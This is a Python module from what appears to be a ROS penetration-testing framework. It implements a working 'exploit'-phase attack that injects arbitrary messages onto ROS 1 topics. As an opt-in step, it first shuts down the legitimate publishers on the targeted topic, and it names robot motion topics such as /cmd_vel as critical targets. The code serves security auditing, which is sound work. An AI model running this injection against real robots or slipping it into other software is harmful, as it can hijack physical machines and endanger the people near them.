"""
ROS 1 message injection module.
Publishes messages of ROS 1 types available in the environment using rospy.
"""
from __future__ import annotations

import os
import time

from rosario_contracts import (
    AttackModule,
    AuditReportSchema,
    TargetParams,
    build_inject_result,
    run_publish_loop,
    suppress_ros1_publishers,
    validate_message_type,
)

CRITICAL_TOPICS = {"/cmd_vel", "/cmd_vel_stamped", "/move_base_simple/goal"}


def _validate_discovered_type(msg_class, requested_type: str) -> None:
    """Refuse publishing a discovered type different from the requested one."""
    actual_type = getattr(msg_class, "_type", None)
    if actual_type and actual_type != requested_type:
        raise ValueError(
            f"Topic advertises {actual_type}, but {requested_type} was requested; "
            "no messages were published"
        )


class ROS1InjectModule(AttackModule):
    MODULE_NAME = "ros1_inject"
    ROS_VERSION = "1"
    PHASE = "exploit"
    DEFAULT_DURATION = 10
    DESCRIPTION = "Publishes messages of available types on ROS 1 topics; does not confirm remote receipt."
    REQUIRED_PARAMS = ["topic", "message_type"]
    OPTIONAL_PARAMS = ["message_payload", "duration_seconds", "suppress_legit_publisher"]

    def validate_params(self, params: TargetParams) -> None:
        if not params.master_uri:
            raise ValueError("Required parameter 'master_uri'")
        if not params.topic:
            raise ValueError("Required parameter 'topic'")
        # Validate message type (shared ROS 1/ROS 2 helper).
        validate_message_type(params.message_type)

    def run(self, params: TargetParams) -> AuditReportSchema:
        import rospy
        import rostopic
        import genpy.message

        os.environ["ROS_MASTER_URI"] = params.master_uri

        # Apply /etc/hosts mappings if provided
        if params.force_host_mapping:
            from modules.ros1_recon import _apply_host_mapping
            _apply_host_mapping(params.force_host_mapping)

        self.log.info(f"Starting ROS 1 injection on {params.topic} (type: {params.message_type})")

        suppress_results = None
        if params.suppress_legit_publisher:
            self.log.warning(f"Silencing legitimate publisher(s) on {params.topic} before injection (opt-in)")
            suppress_results = suppress_ros1_publishers(params.master_uri, [params.topic])
            for node, outcome in suppress_results.items():
                self.log.info(f"suppress: shutdown('{node}') → {outcome}")

        # Resolve the message class dynamically
        msg_class, _, _ = rostopic.get_topic_class(params.topic) or (None, None, None)
        if msg_class is not None:
            _validate_discovered_type(msg_class, params.message_type)
        if msg_class is None:
            # Try importing directly by type name
            pkg, name = params.message_type.split("/")
            import importlib
            mod = importlib.import_module(f"{pkg}.msg")
            msg_class = getattr(mod, name)

        rospy.init_node("rosario_injector", anonymous=True)
        pub = rospy.Publisher(params.topic, msg_class, queue_size=10)

        # Allow the publisher time to register
        time.sleep(1)

        def publish_once() -> None:
            msg = msg_class()
            if params.message_payload:
                genpy.message.fill_message_args(msg, [params.message_payload])
            pub.publish(msg)

        self.log.info(f"Publishing for {params.duration_seconds}s...")
        # Publish loop with progress (shared helper); the worker only
        # provides the rospy adapter (publish, count connections, stay alive).
        count, max_subs = run_publish_loop(
            self.log,
            params.duration_seconds,
            publish_once,
            pub.get_num_connections,
            is_alive=lambda: not rospy.is_shutdown(),
        )

        rospy.signal_shutdown("rosario injection complete")

        self.log.success(f"Injection complete: {count} messages, {max_subs} max subscribers.")

        return build_inject_result(
            module_name=self.MODULE_NAME,
            session_id=params.audit_session_id,
            topic=params.topic,
            message_type=params.message_type,
            message_payload=params.message_payload,
            count=count,
            max_subs=max_subs,
            critical_topics=CRITICAL_TOPICS,
            suppress_results=suppress_results,
        )
